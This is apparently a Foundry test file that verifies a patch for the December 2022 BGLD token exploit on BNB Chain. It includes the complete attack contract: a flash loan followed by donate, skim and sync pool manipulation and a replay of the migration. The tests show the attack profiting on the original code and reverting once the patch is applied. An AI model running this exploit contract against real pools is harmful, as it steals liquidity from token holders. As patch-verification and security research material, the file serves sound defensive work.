// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BGLD (BlackGold, Dec 2022) exploit.
//
// The fix (patch/fix.diff):
//  - old BGLD (0xC2319E…, v1) `_transfer()` took its 10% fee from the SENDER on top of
//    `amount`. A PancakeSwap pair that skim()s its surplus therefore paid 110% of the
//    surplus out of its own reserves, and sync() then re-anchored the reserve at dust.
//    The patched token debits the sender exactly `amount` and takes the fee out of what
//    the recipient receives.
//  - BlackGoldMigration.migrate() pulled `(balance*10/11)-1` v1 to fit the old fee-on-top.
//    With the fee taken from the amount it pulls the whole balance, so the migration keeps
//    its intended economics (whole v1 balance in, balance + 10% bonus v2 out).
//
// The patched runtimes in patch/runtime/<address>.hex are the patched sources (patch/src/…)
// compiled with the on-chain contracts' exact compiler settings, immutables carried over;
// they are built by crypto-training's scripts/build-poc-patch.mjs and are the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-BGLD_exp --match-path test/BGLD_patch.sol -vv

IERC20 constant WBNB_T = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant USDT_T = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant OLD_BGLD = IERC20(0xC2319E87280c64e2557a51Cb324713Dd8d1410a3);
IERC20 constant NEW_BGLD = IERC20(0x169f715CaE1F94C203366a6890053E817C767B7C);
IERC20 constant DEBT_T = IERC20(0xC632F90affeC7121120275610BF17Df9963F181c);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant MIGRATION_PROXY = 0xE445654F3797c5Ee36406dBe88FBAA0DfbdDB2Bb;
address constant MIGRATION_IMPL = 0x67d7249D581169516E49a88eEC11370234100fb7;
address constant BONUS_FROM = 0x077D12657826369A01638500229205995F78e206;
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
Uni_Pair_V2 constant WBNB_OLDBGLD = Uni_Pair_V2(0x7526cC9121Ba716CeC288AF155D110587e55Df8b);
Uni_Pair_V2 constant OLDBGLD_DEBT = Uni_Pair_V2(0x429339fa7A2f2979657B25ed49D64d4b98a2050d);
Uni_Pair_V2 constant NEWBGLD_DEBT = Uni_Pair_V2(0x559D0deAcAD259d970f65bE611f93fCCD1C44261);

interface IMigration {
    function migrate() external;
}

interface IWBNBDeposit {
    function deposit() external payable;
}

/// The DeFiHackLabs attack from test/BGLD_exp.sol (inline in its ContractTest), moved into
/// its own contract so it can run against both versions. Calls and amounts are unchanged.
contract BGLDAttacker {
    function run() external {
        OLD_BGLD.approve(address(ROUTER), type(uint256).max);
        OLD_BGLD.approve(MIGRATION_PROXY, type(uint256).max);
        NEW_BGLD.approve(address(ROUTER), type(uint256).max);
        DEBT_T.approve(address(ROUTER), type(uint256).max);
        DVM(DODO).flashLoan(125 * 1e18, 0, address(this), new bytes(1)); // FlashLoan WBNB
        IMigration(MIGRATION_PROXY).migrate(); // migrate oldBGLD to newBGLD
        newBGLDToDEBT();
        NEWBGLD_DEBT.swap(0, 950 * 1e9, address(this), new bytes(1)); // FlashLoan DEBT
        IMigration(MIGRATION_PROXY).migrate();
        newBGLDToDEBT();
        DEBTToUSDT();
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        WBNB_T.transfer(address(WBNB_OLDBGLD), WBNB_T.balanceOf(address(this)));
        address[] memory path = new address[](2);
        path[0] = address(WBNB_T);
        path[1] = address(OLD_BGLD);
        uint256[] memory values = ROUTER.getAmountsOut(125 * 1e18, path);
        WBNB_OLDBGLD.swap(0, values[1] * 90 / 100, address(this), "");
        OLD_BGLD.transfer(address(WBNB_OLDBGLD), OLD_BGLD.balanceOf(address(WBNB_OLDBGLD)) * 10 + 10);
        WBNB_OLDBGLD.skim(address(this));
        WBNB_OLDBGLD.sync();
        oldBGLDToWBNB();
        WBNB_T.transfer(DODO, 125 * 1e18);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        DEBT_T.transfer(address(OLDBGLD_DEBT), DEBT_T.balanceOf(address(this)));
        (uint256 oldBGLDreserve, uint256 DEBTreserve,) = OLDBGLD_DEBT.getReserves();
        uint256 amountIn = DEBT_T.balanceOf(address(OLDBGLD_DEBT)) - DEBTreserve;
        uint256 amountOut = amountIn * 9975 * oldBGLDreserve / (DEBTreserve * 10_000 + amountIn * 9975);
        OLDBGLD_DEBT.swap(amountOut * 90 / 100, 0, address(this), "");
        OLD_BGLD.transfer(address(OLDBGLD_DEBT), OLD_BGLD.balanceOf(address(OLDBGLD_DEBT)) * 10 + 10);
        OLDBGLD_DEBT.skim(address(this));
        OLDBGLD_DEBT.sync();
        oldBGLDToDEBT();
        uint256 loanAmount = 950 * 1e9;
        DEBT_T.transfer(address(NEWBGLD_DEBT), loanAmount * 10_000 / 9975 + 1000);
    }

    function oldBGLDToWBNB() internal {
        address[] memory path = new address[](2);
        path[0] = address(OLD_BGLD);
        path[1] = address(WBNB_T);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 * 1e6, 0, path, address(this), block.timestamp);
    }

    function newBGLDToDEBT() internal {
        address[] memory path = new address[](2);
        path[0] = address(NEW_BGLD);
        path[1] = address(DEBT_T);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            NEW_BGLD.balanceOf(address(this)) * 90 / 100, 0, path, address(this), block.timestamp
        );
    }

    function oldBGLDToDEBT() internal {
        address[] memory path = new address[](2);
        path[0] = address(OLD_BGLD);
        path[1] = address(DEBT_T);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(100 * 1e6, 0, path, address(this), block.timestamp);
    }

    function DEBTToUSDT() internal {
        address[] memory path = new address[](2);
        path[0] = address(DEBT_T);
        path[1] = address(USDT_T);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            DEBT_T.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract BGLDPatchTest is Test {
    string constant PATCHED_TOKEN_RUNTIME = "patch/runtime/0xc2319e87280c64e2557a51cb324713dd8d1410a3.hex";
    string constant PATCHED_MIGRATION_RUNTIME = "patch/runtime/0x67d7249d581169516e49a88eec11370234100fb7.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_844_529);
        vm.label(address(OLD_BGLD), "oldBGLD");
        vm.label(address(NEW_BGLD), "newBGLD");
        vm.label(MIGRATION_PROXY, "BlackGoldMigration");
        vm.label(address(WBNB_OLDBGLD), "WBNB/oldBGLD");
        vm.label(address(OLDBGLD_DEBT), "oldBGLD/DEBT");
    }

    function _applyPatch() internal {
        vm.etch(address(OLD_BGLD), vm.parseBytes(vm.trim(vm.readFile(PATCHED_TOKEN_RUNTIME))));
        vm.etch(MIGRATION_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_MIGRATION_RUNTIME))));
    }

    function _newAttacker() internal returns (BGLDAttacker) {
        return new BGLDAttacker{salt: bytes32(uint256(0xB61D))}();
    }

    /// Buys old BGLD for `user` with `bnb` BNB through the router.
    function _buyOldBGLD(address user, uint256 bnb) internal returns (uint256 got) {
        vm.deal(user, bnb);
        vm.startPrank(user);
        IWBNBDeposit(address(WBNB_T)).deposit{value: bnb}();
        WBNB_T.approve(address(ROUTER), bnb);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_T);
        path[1] = address(OLD_BGLD);
        uint256 before = OLD_BGLD.balanceOf(user);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bnb, 0, path, user, block.timestamp);
        vm.stopPrank();
        got = OLD_BGLD.balanceOf(user) - before;
    }

    /// Control: on the original code the attack drains the pools into ~18,063 USDT.
    function test_vulnerable_exploitDrainsPools() public {
        BGLDAttacker attacker = _newAttacker();
        attacker.run();
        (uint256 wbnbReserve,,) = WBNB_OLDBGLD.getReserves();
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT_T.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB_T.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: WBNB/oldBGLD WBNB reserve left", wbnbReserve, 18);
        assertGt(USDT_T.balanceOf(address(attacker)), 18_000 ether, "vulnerable: ~18k USDT profit");
        assertGt(WBNB_T.balanceOf(address(attacker)), 8 ether, "vulnerable: the pair's 8.79 WBNB taken");
        assertLt(wbnbReserve, 0.01 ether, "vulnerable: WBNB/oldBGLD drained of WBNB");
    }

    /// The same attack against the patched code: it reverts and every pool keeps its funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 wbnbR0, uint112 wbnbR1,) = WBNB_OLDBGLD.getReserves();
        (uint112 debtR0, uint112 debtR1,) = OLDBGLD_DEBT.getReserves();
        uint256 dodoWbnb = WBNB_T.balanceOf(DODO);
        uint256 bonusBefore = NEW_BGLD.balanceOf(BONUS_FROM);
        uint256 migrationV2 = NEW_BGLD.balanceOf(MIGRATION_PROXY);

        BGLDAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint112 wbnbR0After, uint112 wbnbR1After,) = WBNB_OLDBGLD.getReserves();
        (uint112 debtR0After, uint112 debtR1After,) = OLDBGLD_DEBT.getReserves();
        emit log_named_decimal_uint("patched: attacker USDT", USDT_T.balanceOf(address(attacker)), 18);
        emit log_named_uint("patched: WBNB/oldBGLD oldBGLD reserve (raw)", wbnbR1After);
        assertEq(USDT_T.balanceOf(address(attacker)), 0, "no USDT profit");
        assertEq(WBNB_T.balanceOf(address(attacker)), 0, "no WBNB profit");
        assertEq(wbnbR0After, wbnbR0, "WBNB/oldBGLD keeps its WBNB");
        assertEq(wbnbR1After, wbnbR1, "WBNB/oldBGLD keeps its oldBGLD");
        assertEq(debtR0After, debtR0, "oldBGLD/DEBT keeps its oldBGLD");
        assertEq(debtR1After, debtR1, "oldBGLD/DEBT keeps its DEBT");
        assertEq(WBNB_T.balanceOf(DODO), dodoWbnb, "DODO pool intact");
        assertEq(NEW_BGLD.balanceOf(BONUS_FROM), bonusBefore, "bonus wallet intact");
        assertEq(NEW_BGLD.balanceOf(MIGRATION_PROXY), migrationV2, "migration v2 treasury intact");
    }

    /// The donate + skim + sync lever no longer moves a pair's reserves: skim pays out
    /// exactly the surplus (the skimmer receives it minus the 10% fee) and the pair's
    /// oldBGLD balance stays equal to its reserve.
    function test_patched_skimLeavesPairReservesIntact() public {
        _applyPatch();
        address user = makeAddr("user");
        uint256 bought = _buyOldBGLD(user, 1 ether);
        assertGt(bought, 0, "bought oldBGLD");

        (, uint112 reserveBefore,) = WBNB_OLDBGLD.getReserves();
        assertEq(OLD_BGLD.balanceOf(address(WBNB_OLDBGLD)), reserveBefore, "pair balance == reserve");

        uint256 donation = bought / 2;
        vm.prank(user);
        OLD_BGLD.transfer(address(WBNB_OLDBGLD), donation);
        uint256 surplus = OLD_BGLD.balanceOf(address(WBNB_OLDBGLD)) - reserveBefore;
        assertEq(surplus, donation - (donation / 100) * 10, "pair receives amount minus 10% fee");

        uint256 skimmerBefore = OLD_BGLD.balanceOf(user);
        WBNB_OLDBGLD.skim(user);
        WBNB_OLDBGLD.sync();
        (, uint112 reserveAfter,) = WBNB_OLDBGLD.getReserves();
        emit log_named_uint("patched: oldBGLD reserve before", reserveBefore);
        emit log_named_uint("patched: oldBGLD reserve after skim+sync", reserveAfter);
        assertEq(reserveAfter, reserveBefore, "skim+sync leaves the reserve unchanged");
        assertEq(OLD_BGLD.balanceOf(user) - skimmerBefore, surplus - (surplus / 100) * 10, "skimmer gets surplus minus fee");
    }

    /// Plain transfers: the sender pays exactly `amount`, the recipient gets 90%,
    /// 2% is burnt and 4% + 4% go to the owner and the liquidity wallet as before.
    function test_patched_transferTakesFeeFromAmount() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 bought = _buyOldBGLD(alice, 1 ether);
        uint256 amount = bought; // the whole balance can be sent now
        uint256 supplyBefore = OLD_BGLD.totalSupply();

        vm.prank(alice);
        OLD_BGLD.transfer(bob, amount);

        uint256 fee = (amount / 100) * 10;
        assertEq(OLD_BGLD.balanceOf(alice), 0, "sender debited exactly amount");
        assertEq(OLD_BGLD.balanceOf(bob), amount - fee, "recipient gets amount minus 10%");
        assertEq(supplyBefore - OLD_BGLD.totalSupply(), (amount / 100) * 2, "2% burnt");
    }

    /// Migration still works for an honest holder: the whole v1 balance goes in, the
    /// holder receives that balance plus the 10% bonus in v2, and nothing is left to replay.
    function test_patched_migrateConvertsWholeBalancePlusBonus() public {
        _applyPatch();
        address holder = makeAddr("holder");
        uint256 v1 = _buyOldBGLD(holder, 1 ether);
        uint256 migrationV1Before = OLD_BGLD.balanceOf(MIGRATION_PROXY);

        vm.startPrank(holder);
        OLD_BGLD.approve(MIGRATION_PROXY, type(uint256).max);
        IMigration(MIGRATION_PROXY).migrate();
        vm.stopPrank();

        emit log_named_uint("patched: v1 migrated (raw)", v1);
        emit log_named_uint("patched: v2 received (raw)", NEW_BGLD.balanceOf(holder));
        assertEq(OLD_BGLD.balanceOf(holder), 0, "whole v1 balance migrated");
        assertEq(NEW_BGLD.balanceOf(holder), v1 + v1 / 10, "balance + 10% bonus in v2");
        assertEq(OLD_BGLD.balanceOf(MIGRATION_PROXY) - migrationV1Before, v1 - (v1 / 100) * 10, "migration receives v1 net of fee");

        vm.prank(holder);
        vm.expectRevert(bytes("Migration: no tokens to migrate"));
        IMigration(MIGRATION_PROXY).migrate();
    }
}
